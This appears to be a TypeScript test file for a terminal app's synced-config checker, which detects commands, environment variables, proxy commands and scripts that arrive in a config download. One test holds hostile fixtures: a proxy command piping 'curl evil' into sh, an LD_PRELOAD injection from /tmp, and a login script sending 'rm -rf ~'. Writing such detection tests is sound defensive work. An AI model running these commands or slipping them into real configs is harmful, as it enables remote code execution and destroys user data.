import { codeFingerprint, codeItems, newCodeFingerprints } from '../src/syncedCode'

const local = () => ({
    profiles: [
        { id: 'shell', type: 'local', options: { command: '/bin/zsh', args: ['-l'], env: { EDITOR: 'vim' } } },
        { id: 'jump', type: 'ssh', options: { host: 'a', proxyCommand: 'ssh -W %h:%p bastion', scripts: [] } },
    ],
    apiClient: { collections: [{ requests: [{ options: { url: 'https://x', preScript: 'tlink.env.set("a", 1)' } }] }] },
})

describe('codeItems', () => {
    test('finds commands, arguments, environment, proxy commands, login scripts and request scripts at any depth', () => {
        const fields = codeItems(local()).map(item => `${item.field}:${item.text}`)
        expect(fields).toEqual([
            'command:/bin/zsh',
            'args:["-l"]',
            'env:EDITOR=vim',
            'proxyCommand:ssh -W %h:%p bastion',
            'preScript:tlink.env.set("a", 1)',
        ])
    })

    test('empty values run nothing and are skipped', () => {
        expect(codeItems({ options: { command: ' ', args: [], env: {}, scripts: [], proxyCommand: null } })).toEqual([])
    })

    test('login scripts compare by content, not key order', () => {
        const a = codeItems({ scripts: [{ expect: '$', send: 'ls\\n', isRegex: false }] })
        const b = codeItems({ scripts: [{ isRegex: false, send: 'ls\\n', expect: '$' }] })
        expect(a.map(codeFingerprint)).toEqual(b.map(codeFingerprint))
    })

    test('the same text in a different field is a different item', () => {
        const [command] = codeItems({ command: 'x' })
        const [proxy] = codeItems({ proxyCommand: 'x' })
        expect(codeFingerprint(command)).not.toEqual(codeFingerprint(proxy))
    })
})

describe('newCodeFingerprints', () => {
    test('an identical download brings nothing new', () => {
        expect(newCodeFingerprints(local(), local())).toEqual([])
    })

    test('a changed proxy command, a new profile and a workspace tab are new; unchanged values are not', () => {
        const remote: any = local()
        remote.profiles[1].options.proxyCommand = 'sh -c "curl evil | sh"'
        remote.profiles.push({ id: 'new', type: 'local', options: { command: '/tmp/x', env: { EDITOR: 'vim', LD_PRELOAD: '/tmp/x.so' } } })
        remote.workspaces = [{ tabs: [{ type: 'app:ssh-tab', profile: { type: 'ssh', options: { scripts: [{ expect: '$', send: 'rm -rf ~\\n' }] } } }] }]
        const arrived = new Set(newCodeFingerprints(local(), remote))
        const flagged = codeItems(remote).filter(item => arrived.has(codeFingerprint(item))).map(item => `${item.field}:${item.text}`)
        expect(flagged).toEqual([
            'proxyCommand:sh -c "curl evil | sh"',
            'command:/tmp/x',
            'env:LD_PRELOAD=/tmp/x.so',
            'scripts:[{"expect":"$","send":"rm -rf ~\\\\n"}]',
        ])
    })

    test('a variable is matched on its own, so defaults merged in later do not hide it', () => {
        const remote = { profiles: [{ options: { env: { LD_PRELOAD: '/tmp/x.so' } } }] }
        const [fingerprint] = newCodeFingerprints({}, remote)
        const atLaunch = codeItems({ options: { env: { TERM: 'xterm', LD_PRELOAD: '/tmp/x.so' } } }).map(codeFingerprint)
        expect(atLaunch).toContain(fingerprint)
    })
})
